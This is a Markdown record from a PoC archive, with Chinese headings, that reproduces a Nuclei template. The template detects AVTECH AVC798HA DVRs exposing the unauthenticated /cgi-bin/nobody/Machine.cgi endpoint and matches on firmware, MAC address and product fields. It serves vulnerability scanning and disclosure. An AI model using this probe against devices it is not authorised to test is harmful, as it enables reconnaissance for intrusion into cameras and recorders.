---
title: 'avtech-dvr-exposure: AVTECH AVC798HA DVR - Information Exposure'
cve: ''
severity: 低危
type: ''
vendor: ''
product: AVTECH AVC798HA DVR
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposed-panels/avtech-dvr-exposure.yaml
biupoc_url: https://poc.biu.life/ti/W4RS3fK2fU59kfeprFq9GoQ-0N6S150g-RmuPhq71rAh8Eond80kyPbLd26k7HAOlL5OTeDCxeWPYqkF93KdN4iZSUcmyQkhXkqnMQz90E4
references:
- https://github.com/geeknik/the-nuclei-templates/blob/main/avtech-dvr-exposure.yaml
- https://s4e.io/tools/avtech-avc798ha-dvr-detection-scanner
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposed-panels/avtech-dvr-exposure.yaml
---

# avtech-dvr-exposure: AVTECH AVC798HA DVR - Information Exposure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/W4RS3fK2fU59kfeprFq9GoQ-0N6S150g-RmuPhq71rAh8Eond80kyPbLd26k7HAOlL5OTeDCxeWPYqkF93KdN4iZSUcmyQkhXkqnMQz90E4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：AVTECH AVC798HA DVR
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

AVTECH AVC798HA DVR is susceptible to information exposure. CGI scripts in the /cgi-bin/nobody directory can be accessed without authentication. An attacker can possibly obtain sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: avtech-dvr-exposure

info:
  name: AVTECH AVC798HA DVR - Information Exposure
  author: geeknik
  severity: low
  description: AVTECH AVC798HA DVR is susceptible to information exposure. CGI scripts in the /cgi-bin/nobody directory can be accessed without authentication. An attacker can possibly obtain sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - http://www.avtech.com.tw/
  metadata:
    max-request: 1
  tags: dvr,exposure,avtech,panel,discovery

http:
  - method: GET
    path:
      - "{{BaseURL}}/cgi-bin/nobody/Machine.cgi?action=get_capability"

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        words:
          - "Firmware.Version="
          - "MACAddress="
          - "Product.Type="
        condition: and
# digest: 4a0a00473045022100bcfed143dbdb639763a71500c14d03651dca8119c96a35a6573303e4f0ab3b8c022004176004591cf600b7839581eeca1d385fc751ee86d32ceb6724ee049274c8f8:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_avtech-dvr-exposure-avtech-avc798ha-dvr-information-exposure.yaml`](../../pocs/2025/2025_avtech-dvr-exposure-avtech-avc798ha-dvr-information-exposure.yaml)


## 参考链接

- https://github.com/geeknik/the-nuclei-templates/blob/main/avtech-dvr-exposure.yaml
- https://s4e.io/tools/avtech-avc798ha-dvr-detection-scanner
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposed-panels/avtech-dvr-exposure.yaml
